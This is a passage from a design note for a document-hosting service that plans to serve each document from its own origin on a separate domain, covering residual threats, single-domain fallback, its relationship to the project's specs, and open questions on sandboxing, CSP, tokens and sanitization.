     marker, no popups in v1, and `Cross-Origin-Opener-Policy: same-origin` on
     app-origin HTML pages.
  8. *Domain-wide cookie bombing & cross-doc `Domain=slopcafe.tech` cookie
     channel (permanent non-PSL residual):* documented in §11.1; mitigated by
     operator-only scripted opt-in as a security condition and opportunistic
     `Clear-Site-Data: "cookies"` self-healing below 128 KB.
  9. *`public_id` in DNS/SNI (if reversible base32 is chosen):* closed by
     Decision #3's keyed one-way HMAC label.
- **What it does not buy.** Browser 0-days in the sandbox/CSP implementation
  remain out of scope (same non-guarantee as [`../security-model.md`](../security-model.md)).
  Per-document origins on a separate registrable domain are defense-in-depth on
  top of the sandbox, not a replacement.

## 15. Single-domain degradation (the default)

With `CONTENT_ORIGIN` unset every branch above collapses: `withContentOrigin` is
a pass-through, `rawSrc` returns the same-origin path, both CSP framing
directives stay `'self'`, `SANDBOX` and `RAW_CSP` stay byte-identical to today,
no token is ever minted or checked, and `ALLOW_DOCUMENT_SCRIPTS` is refused. A
deployer who never wants JS never touches wildcard DNS or any of this — that is
the §3 constraint #1 guarantee.

## 16. Relationship to issue #26 and the specs

- **Issue #26 (FE/BE split).** Complementary, not the same work. #26 makes
  **plane 4** (operator/brand UI) optional/forkable; this note relocates
  **plane 2**'s browser bytes to `<docid>.slopcafe.tech` and keeps them
  authoritative. The shared discipline is the three-plane taxonomy: never let
  "frontend" leak into the content byte path.
- **PLATFORM-v2 spec §7.1 ([`agent-knowledge-host-spec-PLATFORM-v2.md`](agent-knowledge-host-spec-PLATFORM-v2.md)).**
  This plan **adopts** PLATFORM-v2 §7.1's per-document origin architecture
  (`<docid>.<content-domain>` on a separate registrable domain, wildcard DNS +
  wildcard TLS, never per-project). PLATFORM-v2 remains frozen as historical
  lineage — §7.1 agrees with this plan and is cross-referenced rather than
  edited. Two concrete SOLO refinements sit on top of PLATFORM-v2 §7:
  1. *DNS-label encoding:* PLATFORM-v2 uses lowercase UUIDs as `docid`; SOLO's
     existing `public_id` is case-sensitive 22-char base64url, so SOLO maps it
     to a lowercase base32 label — either a keyed one-way 26-char HMAC label
     (recommended in Decision #3 so `public_id` does not leak in DNS/SNI) or a
     reversible 27-char base32 bijection (§4.1).
  2. *Scripted sandbox (`allow-same-origin`):* PLATFORM-v2 §7.2's Phase-2 draft
     omitted `allow-same-origin` (forcing opaque origins with no `localStorage`).
     SOLO intentionally grants `sandbox="allow-scripts allow-same-origin"` on
     `<docid>.slopcafe.tech` so stateful scripted tools (e.g., calculators) can
     persist per-document `localStorage`/`IndexedDB` safely across the
     cross-site boundary (§9–§10).
- **SOLO spec §0/§5/§7 ([`agent-knowledge-host-spec-SOLO-v1.md`](agent-knowledge-host-spec-SOLO-v1.md)).**
  When this feature ships (PR 5), SOLO spec §0, §5, and §7 will be updated from
  "single separate content domain … no per-document origin" to as-built
  per-document origins (`<docid>.slopcafe.tech`). Until then the spec's
  current-build sentences stay accurate (same-origin under sandbox+CSP is the
  load-bearing wall today).

## 17. Deferred / open questions

*(See also "Decided vs. open decisions for Kyle" in Status 2026-12 for the
remaining choices before implementation slices begin.)*

- **Sanitizer/authoring layer for scripts (issue #3).** This note is the
  *origin/serving* half. Defining the scripted sanitizer profile
  (`sanitize_scripted` — `<script>` rules, interactive form/canvas/dialog tags,
  keeping `on*=` stripped) is the companion design that this one unblocks.
- **Per-version profile shape & opt-in authority.** Storing the profile on
  `versions` (`versions.script_profile`, recommended in §9) and keeping
  scripted writes **operator-only as a required security condition** while
  `slopcafe.tech` is off the PSL (Decisions #1 and #7) — confirm alongside the
  authoring design.
- **Public Suffix List (PSL) listing for `slopcafe.tech` (not a realistic fix
  for SOLO).** PSL Private submissions require ≥2 years remaining registration
  and PSL guidelines decline small projects not serving thousands of users
  (§11.1); only revisit if Slopcafe ever reaches multi-tenant scale.
- **Token TTL / re-mint UX.** If long-lived open shells with stale iframes
  (or standalone private tabs hitting the ~5 min TTL) prove annoying, a tiny
  same-origin re-mint endpoint (app origin, cookie-gated) could refresh the
  token without a full shell reload. Not needed for v1 of the feature.
- **Curated font library interaction (`font-support-design.md`).** If
  self-hosted `/fonts/*` ships alongside multi-origin mode, expose those static
  font routes on a dedicated static host (or on content origins) and explicitly
  allowlist that origin in `font-src`.
- **Two-Worker split.** Only if code blast-radius isolation on
  `*.slopcafe.tech` is later judged worth the duplicated bindings + deploy
  coordination (§4).
